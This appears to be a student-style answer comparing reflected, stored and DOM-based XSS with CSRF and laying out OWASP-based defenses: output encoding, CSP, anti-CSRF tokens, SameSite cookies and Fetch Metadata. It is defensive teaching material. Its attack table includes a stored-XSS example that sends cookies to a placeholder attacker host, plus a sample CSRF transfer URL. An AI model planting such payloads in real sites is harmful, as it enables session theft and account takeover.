# Q5 – XSS (Reflected, Stored, DOM) & CSRF

## 1. How XSS and CSRF Differ

XSS and CSRF are often confused because both involve a victim's browser sending a request, but their mechanisms and trust models are fundamentally different.

| Aspect | XSS (Cross-Site Scripting) | CSRF (Cross-Site Request Forgery) |
| :--- | :--- | :--- |
| **What is exploited** | The user's **trust in the website** | The website's **trust in the user's browser** [citation:4] |
| **Mechanism** | Injects malicious **script** that executes in the victim's browser | Forces the victim's browser to send a **forged request** (GET/POST) that performs a valid action [citation:4] |
| **Requires user interaction** | Victim must visit a crafted URL or view stored content | Victim must visit an attacker page while authenticated to the target |
| **Goal** | Steal cookies/tokens, alter page content, impersonate user | Perform state-changing actions (change password, transfer funds) without user's knowledge |
| **Session dependency** | Does **not** require an active session to execute payload | **Requires** the victim to have an active authenticated session  |

**Key Distinction:** XSS executes code **inside** the vulnerable site's origin, giving the attacker access to the DOM, cookies, and session tokens. CSRF does **not** read any response—it simply causes the browser to send an authenticated request. The attacker cannot see the result of a CSRF request due to the same-origin policy.

**Important Note:** An XSS vulnerability can be used to **defeat CSRF defenses** by reading anti-CSRF tokens from the page and including them in forged requests. This is why XSS is generally considered more severe.

---

## 2. Attack Type Comparison Table

| Attack Type | How It Works | Mitigation |
| :--- | :--- | :--- |
| **Reflected XSS** | Malicious script is part of the **current HTTP request** (e.g., URL parameter) and is "reflected" back in the response without storage. Victim must click a crafted link [citation:1][citation:6]. Example: `?q=<script>alert(1)</script>` | **Output encoding** (HTML entity encoding for HTML body context) [citation:5]; input validation (allow-list); CSP as defense-in-depth [citation:1] |
| **Stored XSS** | Malicious script is **persistently stored** (database, comment field) and served to all users who view the affected page. Most dangerous type [citation:6]. Example: comment containing `<script>fetch('https://evil.com/?c='+document.cookie)</script>` | **Output encoding at every output point** [citation:5]; HTML sanitization if rich text is required (maintained library); CSP as backstop [citation:2] |
| **DOM-based XSS** | Attack occurs **entirely client-side**. JavaScript reads attacker-controlled data (URL fragment, `location.hash`) and writes it to a dangerous sink (`innerHTML`) without sanitization. Server never sees the payload [citation:6][citation:1]. | **Avoid dangerous sinks** (`innerHTML`, `document.write`); use `textContent` or `insertAdjacentText` [citation:2]; client-side encoding; CSP |
| **CSRF** | Attacker crafts a request to a state-changing endpoint (e.g., `/transfer?amount=1000&to=attacker`) and tricks the authenticated victim's browser into sending it. The browser automatically includes session cookies [citation:3][citation:4]. | **Anti-CSRF tokens** (synchronizer token pattern); `SameSite` cookie attribute; Fetch Metadata headers (`Sec-Fetch-Site`) [citation:3] |

---

## 3. Mitigation Details

### 3.1 XSS Mitigation: Output Encoding (Primary Defense)

The primary defense against all XSS types is **context-aware output encoding**—encoding untrusted data at the exact point it is written into the page, for the specific context it lands in [citation:5][citation:2].

| Context | Encoding Method |
| :--- | :--- |
| **HTML body** | HTML entity encoding: `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;` [citation:5] |
| **HTML attribute** | Attribute encoding; surround value with quotes [citation:5] |
| **JavaScript string** | JavaScript encoding (not just escaping quotes) [citation:5] |
| **URL parameter** | Percent encoding [citation:5] |
| **CSS** | CSS hex encoding [citation:5] |

**Critical rules:**
- **Never** insert untrusted data into `<script>` blocks, event handlers (`onclick`), or `eval()` [citation:2].
- For DOM-based XSS: use `textContent` instead of `innerHTML`; avoid `document.write()` [citation:2][citation:10].
- Input validation (allow-list) is **secondary**—it cannot replace output encoding because the same input may be used in multiple contexts [citation:5].

### 3.2 XSS Mitigation: Content Security Policy (CSP)

CSP is a **defense-in-depth backstop**, not a replacement for output encoding [citation:5][citation:7].

- `script-src 'self'` blocks inline scripts and external scripts from untrusted origins.
- A strict CSP prevents an injected `<script>` payload from executing even if it reaches the page.
- **Limitations:** CSP does not prevent the injection itself; it mitigates impact. It can be bypassed if misconfigured (e.g., `unsafe-inline`, allow-listed CDNs with JSONP endpoints) [citation:7][citation:12].

**Recommended CSP directives:**

* Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'


### 3.3 CSRF Mitigation: Anti-CSRF Tokens

The **Synchronizer Token Pattern** is the most robust CSRF defense [citation:3].

**How it works:**
1. Server generates a cryptographically random token tied to the user's session.
2. Token is embedded in forms as a hidden field (or custom header for AJAX).
3. On state-changing requests, server validates that the submitted token matches the session-bound token.
4. Attacker cannot read the token due to the same-origin policy, so they cannot forge a valid request.

**Implementation notes:**
- Tokens must be **per-session** and **cryptographically strong** [citation:3].
- Never send tokens in URLs (leaked via Referer, logs, browser history).
- Use `POST` (not GET) for state-changing actions.
- The **Signed Double-Submit Cookie** pattern is an alternative for stateless apps, but the naive version is discouraged [citation:3].

### 3.4 CSRF Mitigation: SameSite Cookies & Fetch Metadata

**SameSite cookie attribute:**
- `SameSite=Lax` (default in modern browsers): cookies not sent on cross-site POST requests.
- `SameSite=Strict`: cookies never sent on cross-site requests.
- Provides partial protection but is not a complete CSRF defense on its own.

**Fetch Metadata headers:**
- Modern browsers send `Sec-Fetch-Site` header indicating request origin relationship (`same-origin`, `same-site`, `cross-site`).
- Servers can block requests with `Sec-Fetch-Site: cross-site` to state-changing endpoints [citation:3].
- **98%+ browser coverage** as of 2023; recommended as a lightweight complement to tokens [citation:3].

---

## 4. Summary

| Defense Layer | XSS | CSRF |
| :--- | :--- | :--- |
| **Primary** | Context-aware output encoding | Anti-CSRF tokens (Synchronizer Token Pattern) |
| **Secondary** | Input validation (allow-list) | `SameSite` cookies |
| **Defense-in-depth** | CSP (`script-src 'self'`) | Fetch Metadata headers (`Sec-Fetch-Site`) |
| **Never rely on** | WAF alone; CSP alone [citation:5] | `SameSite` alone; naive double-submit cookies [citation:3] |

---

## References

1. OWASP Top 10 2021 – A03 Injection / XSS [citation:1]
2. Safeguard.sh – XSS Prevention (OWASP rules) [citation:2]
3. OWASP CSRF Prevention Cheat Sheet [citation:3]
4. ScienceDirect – XSS vs CSRF [citation:4]
5. OWASP XSS Prevention Cheat Sheet [citation:5]
6. Offensive360 – XSS Types and Prevention [citation:6]
7. Safeguard.sh – CSP vs Output Encoding [citation:7]
8. OWASP DOM-based XSS Prevention Cheat Sheet [citation:10]
9. OWASP Delhi mailing list – XSS/CSRF distinction 